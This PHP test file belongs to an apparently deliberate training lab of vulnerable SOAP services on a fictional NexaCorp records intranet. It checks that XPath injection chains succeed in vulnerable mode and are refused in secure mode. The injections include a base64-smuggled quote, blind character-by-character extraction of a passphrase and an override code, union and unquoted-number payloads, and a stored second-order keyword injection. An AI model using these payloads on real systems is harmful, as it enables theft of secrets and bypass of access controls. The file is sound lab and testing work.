<?php

declare(strict_types=1);

// Very Hard and Insane SOAP labs (PLAN §14) on the intranet's RecordsArchive service: SOAP-VH-01 retention check
// (blind, through SOAP encoding), SOAP-INS-03 sealed records index (data extraction, then a box number without
// quotes) and SOAP-INS-04 record alerts (a stored keyword evaluated later, blind, then a hold lift). Each exploit
// or chain works in vulnerable mode, every injection step is blocked in secure mode, and the normal use reads the
// same in both.

use NexaCorp\Intranet\ArchiveMessage;
use NexaCorp\Intranet\Labs\RecordAlerts;
use NexaCorp\Intranet\Labs\RetentionCheck;
use NexaCorp\Intranet\Labs\SealedBoxes;
use NexaCorp\Intranet\Server;

const ARCHIVE_ACTION = 'urn:nexacorp:records-centre:2012#';

/** A RecordsArchive operation element. Each part is [text as markup, xsi:type or null]; a string is xsd:string. */
function archive_body(string $operation, array $parts): string
{
    $xml = '<arc:' . $operation . ' xmlns:arc="' . ArchiveMessage::NS . '" '
        . 'xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema">';
    foreach ($parts as $name => $part) {
        [$text, $type] = is_array($part) ? $part : [htmlspecialchars($part, ENT_XML1), 'xsd:string'];
        $xml .= '<' . $name . ($type === null ? '' : ' xsi:type="' . $type . '"') . '>' . $text . '</' . $name . '>';
    }
    return $xml . '</arc:' . $operation . '>';
}

function base64_part(string $value): array
{
    return [base64_encode($value), 'xsd:base64Binary'];
}

/** A RecordsArchive call as the portal relays it (envelope as text, SOAP version, action, the caller). */
function archive_call(Server $server, string $op, string $operation, array $parts, string $version = '1.1',
                      ?array $actor = JORDAN, ?string $envelope = null): array
{
    [$status, $payload] = request($server, 'POST', '/v1/ops/' . $op, ['params' => [
        'envelope' => $envelope ?? soap_envelope(archive_body($operation, $parts), $version),
        'soap_version' => $version, 'action' => ARCHIVE_ACTION . $operation], 'actor' => $actor,
        'request_ref' => 'r-test'], ['x-nexacorp-service-key' => SERVICE_KEY]);
    same(200, $status, "HTTP status of $op");
    return $payload;
}

/** A call of the /settings/alerts page's operations, as the signed-in employee. */
function alerts_op(Server $server, string $op, array $params = [], ?array $actor = JORDAN): array
{
    [$status, $payload] = request($server, 'POST', '/v1/ops/' . $op,
        ['params' => (object) $params, 'actor' => $actor, 'request_ref' => 'r-test'],
        ['x-nexacorp-service-key' => SERVICE_KEY]);
    same(200, $status, "HTTP status of $op");
    return $payload;
}

/**
 * The parts of a RecordsArchive reply the tests look at: the fault, and the texts of the reply's elements by name.
 *
 * @return array{status: int, fault: ?string, reason: ?string, text: Closure(string): list<string>, attr: Closure(string, string): list<string>, body: string}
 */
function archive_reply(array $payload): array
{
    $result = $payload['result'] ?? ['status' => 0, 'body' => ''];
    $document = new DOMDocument();
    $parsed = $result['body'] !== '' && $document->loadXML($result['body'], LIBXML_NONET);
    check($parsed, 'the reply is well-formed XML');
    $fault = null;
    $reason = null;
    if ($parsed) {
        foreach (['faultcode', 'faultstring'] as $i => $name) {
            $node = $document->getElementsByTagName($name)->item(0);
            if ($node !== null) {
                $i === 0 ? $fault = trim($node->textContent) : $reason = trim($node->textContent);
            }
        }
        $value = $document->getElementsByTagNameNS(SOAP12, 'Value')->item(0);
        if ($value !== null) {
            $fault = trim($value->textContent);
            $reason = trim($document->getElementsByTagNameNS(SOAP12, 'Text')->item(0)?->textContent ?? '');
        }
    }
    $text = static function (string $name) use ($document): array {
        $found = [];
        foreach ($document->getElementsByTagNameNS(ArchiveMessage::NS, $name) as $node) {
            $found[] = $node->textContent;
        }
        return $found;
    };
    $attr = static function (string $name, string $attribute) use ($document): array {
        $found = [];
        foreach ($document->getElementsByTagNameNS(ArchiveMessage::NS, $name) as $node) {
            $found[] = $node->getAttribute($attribute);
        }
        return $found;
    };
    return ['status' => $result['status'], 'fault' => $fault, 'reason' => $reason, 'text' => $text, 'attr' => $attr,
        'body' => $result['body']];
}

test('SOAP Very Hard and Insane labs: one vulnerable and one secure region per lab class', function (): void {
    foreach ([RetentionCheck::class, SealedBoxes::class, RecordAlerts::class] as $class) {
        $lines = array_map('trim', file((string) (new ReflectionClass($class))->getFileName(), FILE_IGNORE_NEW_LINES));
        $markers = array_values(array_filter($lines, static fn (string $l): bool =>
            preg_match('#^// @(region (vulnerable|secure)|endregion)$#', $l) === 1));
        same(['// @region vulnerable', '// @endregion', '// @region secure', '// @endregion'], $markers, $class);
    }
});

// ------------------------------------------------------------------------------------------ SOAP-VH-01

function retention(Server $server, array|string $reference, string $version = '1.1', ?string $envelope = null): array
{
    return archive_reply(archive_call($server, 'soap.archive_check_retention', 'CheckRetention',
        ['reference' => $reference], $version, JORDAN, $envelope));
}

/** The oracle: CheckRetention with a base64Binary reference that closes the literal and asks $condition. */
function retention_asks(Server $server, string $condition): ?bool
{
    $reply = retention($server, base64_part("x'or " . $condition . " and'a"));
    return $reply['fault'] === null ? ($reply['text']('retained') === ['true']) : null;
}

function release_deposit(Server $server, string $archive, string $passphrase): array
{
    $payload = archive_call($server, 'soap.archive_release', 'ReleaseArchive',
        ['archive' => $archive, 'passphrase' => $passphrase]);
    return [archive_reply($payload), $payload];
}

test('SOAP-VH-01 parity: retention checks read the same in both modes, in every encoding and SOAP version', function (): void {
    $replies = [];
    foreach (['vulnerable', 'secure'] as $mode) {
        $server = seeded($mode);
        $seen = [];
        foreach ([['RC-2022-0063', 'true'], ['RC-2019-0142', 'false'], ['RC-2021-0217', 'false'],
                  ['RC-2099-0001', 'false']] as [$reference, $expected]) {
            foreach ([$reference, base64_part($reference), ["  $reference ", 'xsd:token'], [$reference, null]] as $form) {
                $reply = retention($server, $form);
                same([200, null, [$expected]], [$reply['status'], $reply['fault'], $reply['text']('retained')],
                    "$mode $reference " . show($form));
            }
            $soap12 = retention($server, $reference, '1.2');
            same([200, [$expected]], [$soap12['status'], $soap12['text']('retained')], "$mode $reference SOAP 1.2");
            $seen[] = comparable(archive_call($server, 'soap.archive_check_retention', 'CheckRetention',
                ['reference' => $reference]));
        }
        $replies[$mode] = $seen;
    }
    same($replies['vulnerable'], $replies['secure'], 'same replies in both modes');
});

test('SOAP-VH-01 layers: the screen, the types and the length limit are the same in both modes', function (): void {
    foreach (['vulnerable', 'secure'] as $mode) {
        $server = seeded($mode);
        $screened = static fn (array $reply): bool => $reply['fault'] === 'soap:Client'
            && $reply['reason'] === 'The request contains characters that are not allowed.';
        foreach (["x' or '1'='1", 'x&#39; or 1=1', 'x&apos;', 'RC-2022-0063 &#111;r 1', 'a OR b', 'a and b',
                  'contains', '<![CDATA[x]]>'] as $markup) {
            check($screened(retention($server, [$markup, 'xsd:string'])), "$mode screened: $markup");
        }
        $date = retention($server, ['2026-01-01', 'xsd:date']);
        same(['soap:Client', 'reference: xsi:type must be xsd:string, xsd:token, xsd:int or xsd:base64Binary.'],
            [$date['fault'], $date['reason']], "$mode other types");
        same('reference is not a valid xsd:int.', retention($server, ['12a', 'xsd:int'])['reason'], "$mode int");
        same('reference is not valid xsd:base64Binary.', retention($server, ['%%%', 'xsd:base64Binary'])['reason'],
            "$mode bad base64");
        same('reference: at most 48 characters.', retention($server, base64_part(str_repeat('A', 49)))['reason'],
            "$mode decoded length");
        same('reference is required.', archive_reply(archive_call($server, 'soap.archive_check_retention',
            'CheckRetention', []))['reason'], "$mode missing part");
        same('soap:Client', archive_reply(archive_call($server, 'soap.archive_check_retention', 'CheckRetention',
            [], '1.1', JORDAN, '<!DOCTYPE x [<!ENTITY a "b">]><x/>'))['fault'], "$mode DOCTYPE");
    }
});

test('SOAP-VH-01 exploit: base64Binary carries the quote; one bit per check gives the passphrase (vulnerable)', function (): void {
    $server = seeded('vulnerable');
    same([true, false], [retention_asks($server, '1=1'), retention_asks($server, '1=2')], 'the oracle flips');
    same(true, retention_asks($server, 'count(//passphrase)=1'), 'one passphrase');
    same(true, retention_asks($server, 'string-length(//passphrase)=8'), 'its length');
    $alphabet = 'abcdefghijkmnpqrstuvwxyz23456789';
    $found = '';
    for ($i = 1; $i <= 8; $i++) {
        foreach (str_split($alphabet) as $c) {
            $condition = "substring(//passphrase,$i,1)='$c'";
            check(strlen("x'or $condition and'a") <= RetentionCheck::MAX_REFERENCE, 'the payload fits');
            if (retention_asks($server, $condition)) {
                $found .= $c;
                break;
            }
        }
    }
    same(DEPOSIT_PASSPHRASE, $found, 'the extracted passphrase');
    [$reply, $raw] = release_deposit($server, RetentionCheck::SEEDED_DEPOSIT, $found);
    same([200, null, ['true']], [$reply['status'], $reply['fault'], $reply['text']('released')], 'released');
    same(['type' => 'archive.unlocked', 'object' => 'ARC-2026-0118'], $raw['meta']['event'], 'the release event');
    same(['ARC-2026-0118'], $raw['meta']['selected'], 'selected deposit');
});

test('SOAP-VH-01 secure: the decoded reference must be a retention reference, so the oracle never flips', function (): void {
    $server = seeded('secure');
    foreach (['1=1', "substring(//passphrase,1,1)='" . DEPOSIT_PASSPHRASE[0] . "'"] as $condition) {
        $reply = retention($server, base64_part("x'or " . $condition . " and'a"));
        same(['soap:Client', 'reference is a retention reference such as RC-2022-0063.'],
            [$reply['fault'], $reply['reason']], "refused: $condition");
    }
    check(!str_contains(json_encode(retention($server, base64_part("x']|//passphrase|/x[@a='"))), DEPOSIT_PASSPHRASE),
        'no passphrase');
});

test('SOAP-VH-01 release: the passphrase is compared in code, attempts are limited', function (): void {
    foreach (['vulnerable', 'secure'] as $mode) {
        $server = seeded($mode);
        same([['soap:Client', 'The passphrase is not correct for this deposit.'], 'invalid_code'],
            (static function () use ($server): array {
                [$reply, $raw] = release_deposit($server, 'ARC-2026-0118', 'wrong');
                return [[$reply['fault'], $reply['reason']], $raw['meta']['error_kind']];
            })(), "$mode wrong passphrase");
        same('Deposit ARC-2026-0124 is not awaiting release.',
            release_deposit($server, 'ARC-2026-0124', DEPOSIT_PASSPHRASE)[0]['reason'], "$mode other deposit");
        same('There is no deposit ARC-2026-9999.', release_deposit($server, 'ARC-2026-9999', 'x')[0]['reason'],
            "$mode unknown deposit");
        same(['true'], release_deposit($server, 'ARC-2026-0118', DEPOSIT_PASSPHRASE)[0]['text']('released'),
            "$mode right passphrase");
    }
    $server = seeded('vulnerable');
    for ($i = 0; $i < 10; $i++) {
        release_deposit($server, 'ARC-2026-0118', 'wrong' . $i);
    }
    $limited = archive_call($server, 'soap.archive_release', 'ReleaseArchive',
        ['archive' => 'ARC-2026-0118', 'passphrase' => DEPOSIT_PASSPHRASE]);
    same([false, 'rate_limited'], [$limited['ok'], $limited['error']['kind'] ?? null], 'the 11th attempt is refused');
});

test('SOAP-VH-01 seed: the passphrase exists only after a reset, outside the dataset', function (): void {
    $dataset = (string) file_get_contents(LABS_DIR . '/' . RetentionCheck::ID . '/data/' . RetentionCheck::DATASET);
    check(preg_match('#<deposit id="ARC-2026-0118"[^>]*>\s*<passphrase\s*(/>|></passphrase>)#', $dataset) === 1,
        'empty passphrase in the dataset');
    check(!str_contains($dataset, DEPOSIT_PASSPHRASE), 'no seed value in the dataset');
});

// ------------------------------------------------------------------------------------------ SOAP-INS-03

function sealed_index(Server $server, array|string $hold): array
{
    $payload = archive_call($server, 'soap.archive_sealed_index', 'GetSealedIndex', ['hold' => $hold]);
    return [archive_reply($payload), $payload];
}

function box_manifest(Server $server, array|string $box): array
{
    $payload = archive_call($server, 'soap.archive_box_manifest', 'GetBoxManifest', ['box' => $box]);
    return [archive_reply($payload), $payload];
}

test('SOAP-INS-03 parity: the sealed index and open boxes read the same in both modes', function (): void {
    $replies = [];
    foreach (['vulnerable', 'secure'] as $mode) {
        $server = seeded($mode);
        [$index, $raw] = sealed_index($server, 'LH-2026-01');
        same([200, ['2'], ['BOX-5203', 'BOX-5207']], [$index['status'], $index['text']('count'),
            $index['attr']('box', 'id')], "$mode listed boxes");
        same(['2026-02-03', '2026-02-03'], $index['attr']('sealed', 'on'), "$mode seal dates");
        same(['Tribunal claim 2026/014: personnel file copies', 'Tribunal claim 2026/014: grievance records'],
            $index['text']('label'), "$mode labels");
        same(['0'], sealed_index($server, 'LH-2099-01')[0]['text']('count'), "$mode unknown hold");
        [$open, $rawOpen] = box_manifest($server, '4412');
        same([200, ['DOC-2024-0023', 'DOC-2024-0036', 'DOC-2024-0060']], [$open['status'],
            $open['attr']('item', 'doc')], "$mode open box");
        same(['BOX-4412'], $rawOpen['meta']['selected'], "$mode selected box");
        $sealed = box_manifest($server, '5203')[0];
        same(['soap:Client', 'Box 5203 is sealed under a legal hold. Its manifest is not available.'],
            [$sealed['fault'], $sealed['reason']], "$mode sealed box");
        same('There is no box 9999 at the Records Centre.', box_manifest($server, '9999')[0]['reason'], "$mode no box");
        same('box is a box number such as 4412.', box_manifest($server, 'BOX-4412')[0]['reason'], "$mode not a number");
        same(['DOC-2024-0023', 'DOC-2024-0036', 'DOC-2024-0060'], box_manifest($server, [' 4412 ', 'xsd:int'])[0]['attr'](
            'item', 'doc'), "$mode typed as the WSDL declares it");
        same('box is not a valid xsd:int.', box_manifest($server, ['8814]/seal/@code|/x[0', 'xsd:int'])[0]['reason'],
            "$mode typed values are checked");
        same('hold: at most 32 characters.', sealed_index($server, str_repeat('L', 33))[0]['reason'], "$mode hold length");
        $replies[$mode] = [comparable($raw), comparable($rawOpen)];
    }
    same($replies['vulnerable'], $replies['secure'], 'same replies in both modes');
});

test('SOAP-INS-03 chain: a union lists the withheld box, then its seal through a number without quotes (vulnerable)', function (): void {
    $server = seeded('vulnerable');
    [$index, $raw] = sealed_index($server, "LH-2026-01']/box|/x[@y='");
    same([200, ['BOX-5203', 'BOX-5207', 'BOX-8814']], [$index['status'], $index['attr']('box', 'id')], 'every box');
    same(['5203', '5207', '8814'], $index['attr']('box', 'number'), 'box numbers');
    same('Tribunal claim 2026/014: settlement correspondence', $index['text']('label')[2], 'the withheld box');
    same(['BOX-5203', 'BOX-5207', 'BOX-8814'], $raw['meta']['selected'], 'selected');
    check(!str_contains($index['body'], BOX_SEAL_CODE), 'the index never writes seal codes');

    same('Box 8814 is sealed under a legal hold. Its manifest is not available.',
        box_manifest($server, '8814')[0]['reason'], 'the box is sealed');
    [$manifest, $raw] = box_manifest($server, '8814]/seal/@code|/x[0');
    same([200, null, [BOX_SEAL_CODE]], [$manifest['status'], $manifest['fault'], $manifest['text']('item')], 'the seal code');
    same(['BOX-8814'], $raw['meta']['selected'], 'selected is the box');
    $all = box_manifest($server, '8814]/seal/@*|/x[0')[0];
    same(['2026-11-30', 'E1015', BOX_SEAL_CODE], $all['text']('item'), 'every attribute of the seal');
});

test('SOAP-INS-03 guards: only the named box is written, quotes and long holds are refused', function (): void {
    $server = seeded('vulnerable');
    foreach (['4412 or 1=1]/seal/@code|/x[0', '4412]/../hold/box/seal/@code|/x[0', '5203]/../box/seal/@code|/x[0',
              '4412]|//seal/@code|/x[0'] as $box) {
        [$reply] = box_manifest($server, $box);
        check(!str_contains($reply['body'], BOX_SEAL_CODE), "no other box's seal: $box");
    }
    same('box is a box number such as 4412.', box_manifest($server, "8814]/seal[@code!='']|/x[0")[0]['reason'],
        'quotes refused');
    same('hold: at most 32 characters.', sealed_index($server, "']|//box[starts-with(seal/@code,'SC-')]|/x['")[0]['reason'],
        'no room for a blind question in the index');
});

test('SOAP-INS-03 secure: every injection step is refused and the seal code never leaves', function (): void {
    $server = seeded('secure');
    [$index] = sealed_index($server, "LH-2026-01']/box|/x[@y='");
    same(['soap:Client', 'hold is a legal hold reference such as LH-2025-02.'], [$index['fault'], $index['reason']],
        'index');
    foreach (['8814]/seal/@code|/x[0', '8814]/seal/@*|/x[0', '8814 or 1=1'] as $box) {
        [$reply] = box_manifest($server, $box);
        same('box is a box number such as 4412.', $reply['reason'], "manifest: $box");
        check(!str_contains($reply['body'], BOX_SEAL_CODE), "no seal code: $box");
    }
    same('Box 8814 is sealed under a legal hold. Its manifest is not available.',
        box_manifest($server, '8814')[0]['reason'], 'sealed');
});

test('SOAP-INS-03 seed: the seal code exists only after a reset, outside the dataset', function (): void {
    $dataset = (string) file_get_contents(LABS_DIR . '/' . SealedBoxes::ID . '/data/' . SealedBoxes::DATASET);
    check(preg_match('#<seal sealed-on="2026-11-30" sealed-by="E1015" code=""\s*/>#', $dataset) === 1,
        'empty seal code in the dataset');
    check(!str_contains($dataset, BOX_SEAL_CODE), 'no seed value in the dataset');
    $r = lab(SealedBoxes::class, ['seal_code' => BOX_SEAL_CODE])->run('soap.archive_box_manifest', ['envelope' =>
        soap_envelope(archive_body('GetBoxManifest', ['box' => '8814]/seal/@code|/x[0'])), 'soap_version' => '1.1'],
        'vulnerable');
    check(str_contains($r->result['body'], BOX_SEAL_CODE), 'seeded through DOM');
});

// ------------------------------------------------------------------------------------------ SOAP-INS-04

function my_alerts(Server $server, ?array $actor = JORDAN): array
{
    return archive_reply(archive_call($server, 'soap.archive_my_alerts', 'GetMyAlerts', [], '1.1', $actor));
}

/** Stores $keyword as the alert keyword, then asks GetMyAlerts for its count. */
function alert_count(Server $server, string $keyword): ?int
{
    $saved = alerts_op($server, 'alerts.save', ['keyword' => $keyword]);
    if (!$saved['ok']) {
        return null;
    }
    $notices = my_alerts($server)['text']('notices');
    return $notices === [] ? null : (int) $notices[0];
}

function lift_hold(Server $server, string $hold, string $code): array
{
    $payload = archive_call($server, 'soap.archive_lift_hold', 'LiftHold', ['hold' => $hold, 'overrideCode' => $code]);
    return [archive_reply($payload), $payload];
}

test('SOAP-INS-04 parity: alert keywords are saved per employee and counted the same in both modes', function (): void {
    $replies = [];
    foreach (['vulnerable', 'secure'] as $mode) {
        $server = seeded($mode);
        same(null, alerts_op($server, 'alerts.keyword')['result']['alert'], "$mode no keyword yet");
        same([200, [], []], (static function () use ($server): array {
            $r = my_alerts($server);
            return [$r['status'], $r['text']('alert'), $r['text']('notices')];
        })(), "$mode no alerts yet");
        same(3, alert_count($server, 'Preservation notice'), "$mode three preservation notices");
        same(2, alert_count($server, 'Orion Freight'), "$mode Orion Freight notices");
        same(1, alert_count($server, '2026/014'), "$mode the tribunal claim");
        same(0, alert_count($server, 'preservation notice'), "$mode case-sensitive");
        $kept = alerts_op($server, 'alerts.keyword')['result']['alert'];
        same('preservation notice', $kept['keyword'] ?? null, "$mode the page shows the last keyword");
        same(null, alerts_op($server, 'alerts.keyword', [], MANAGER)['result']['alert'], "$mode per employee");
        same([], my_alerts($server, MANAGER)['text']('notices'), "$mode another employee has none");
        same([false, 'validation'], (static function () use ($server): array {
            $r = alerts_op($server, 'alerts.save', ['keyword' => str_repeat('a', 61)]);
            return [$r['ok'], $r['error']['kind'] ?? null];
        })(), "$mode keyword length");
        same([false, 'unauthorized'], (static function () use ($server): array {
            $r = alerts_op($server, 'alerts.save', ['keyword' => 'x'], null);
            return [$r['ok'], $r['error']['kind'] ?? null];
        })(), "$mode signed out");
        same('Authentication required: send an API token.', my_alerts($server, null)['reason'], "$mode SOAP caller");
        [$wrong] = lift_hold($server, 'LH-2025-02', 'WRONG123');
        same(['soap:Client', 'The override code is not correct for this hold.'], [$wrong['fault'], $wrong['reason']],
            "$mode wrong code");
        same('Hold LH-2026-01 has no approved lift.', lift_hold($server, 'LH-2026-01', 'X')[0]['reason'],
            "$mode no lift");
        [$lifted, $raw] = lift_hold($server, 'LH-2025-02', HOLD_OVERRIDE_CODE);
        same([200, ['lifted'], [HOLD_RELEASE_REFERENCE]], [$lifted['status'], $lifted['text']('status'),
            $lifted['text']('releaseReference')], "$mode the right code lifts the hold");
        alert_count($server, 'Preservation notice');
        $replies[$mode] = [comparable(archive_call($server, 'soap.archive_my_alerts', 'GetMyAlerts', [])),
            comparable($raw)];
    }
    // The saved time comes from the test clock, so the two runs agree.
    same($replies['vulnerable'], $replies['secure'], 'same replies in both modes');
});

test('SOAP-INS-04 chain: a stored keyword turns the count into an oracle for the override code (vulnerable)', function (): void {
    $server = seeded('vulnerable');
    same([7, 0], [alert_count($server, "~') or 1=1 or ('"), alert_count($server, "~') or 1=2 or ('")], 'the count flips');
    same(7, alert_count($server, "~') or string-length(//@override)=8 or ('"), 'the code has 8 characters');
    same(0, alert_count($server, "~') or count(//@reference)>0 or ('"), 'the release reference is not in the document');
    $alphabet = 'ABCDEFGHJKLMNPQRSTUVWXYZ23456789';
    $found = '';
    for ($i = 1; $i <= 8; $i++) {
        foreach (str_split($alphabet) as $c) {
            $keyword = "~') or substring(//@override,$i,1)=('$c";
            check(mb_strlen($keyword) <= RecordAlerts::MAX_KEYWORD, 'the keyword fits');
            if (alert_count($server, $keyword) > 0) {
                $found .= $c;
                break;
            }
        }
    }
    same(HOLD_OVERRIDE_CODE, $found, 'the extracted override code');
    $r = my_alerts($server);
    check(str_contains((string) $r['body'], "~') or substring(//@override,8,1)"), 'GetMyAlerts echoes the keyword as text');
    [$lifted, $raw] = lift_hold($server, RecordAlerts::SEEDED_HOLD, $found);
    same([HOLD_RELEASE_REFERENCE], $lifted['text']('releaseReference'), 'the release reference');
    same(['LH-2025-02'], $raw['meta']['selected'], 'selected hold');
});

test('SOAP-INS-04 secure: keywords are validated when saved and quoted when read back', function (): void {
    $server = seeded('vulnerable');
    same(7, alert_count($server, "~') or 1=1 or ('"), 'stored while the build was vulnerable');
    mode($server, RecordAlerts::ID, 'secure');
    same(['0'], my_alerts($server)['text']('notices'), 'a keyword stored earlier is only text');
    $refused = alerts_op($server, 'alerts.save', ['keyword' => "~') or 1=1 or ('"]);
    same([false, 'validation'], [$refused['ok'], $refused['error']['kind'] ?? null], 'a quote is refused');
    same(0, alert_count($server, 'Freight or 1 or 2'), 'no quote, no injection');
    foreach (str_split('ABCDEFGHJKLMNPQRSTUVWXYZ23456789') as $c) {
        check(alert_count($server, "~') or substring(//@override,1,1)=('$c") === null, "refused: $c");
    }
});

test('SOAP-INS-04 seed: the override code and the release reference exist only after a reset', function (): void {
    $dataset = (string) file_get_contents(LABS_DIR . '/' . RecordAlerts::ID . '/data/' . RecordAlerts::DATASET);
    check(preg_match('#<lift approved-by="E1005" approved-on="2026-11-27" override="" reference=""\s*/>#', $dataset) === 1,
        'empty lift in the dataset');
    check(!str_contains($dataset, HOLD_OVERRIDE_CODE) && !str_contains($dataset, HOLD_RELEASE_REFERENCE),
        'no seed values in the dataset');
    $server = seeded('vulnerable');
    reset_lab($server, RecordAlerts::ID, ['override_code' => 'ZZZZ2222', 'release_reference' => 'RR-ZZZZZZZZZZ']);
    same(['RR-ZZZZZZZZZZ'], lift_hold($server, 'LH-2025-02', 'ZZZZ2222')[0]['text']('releaseReference'), 'new values');
    same(null, alerts_op($server, 'alerts.keyword')['result']['alert'], 'a reset drops the saved keywords');
});
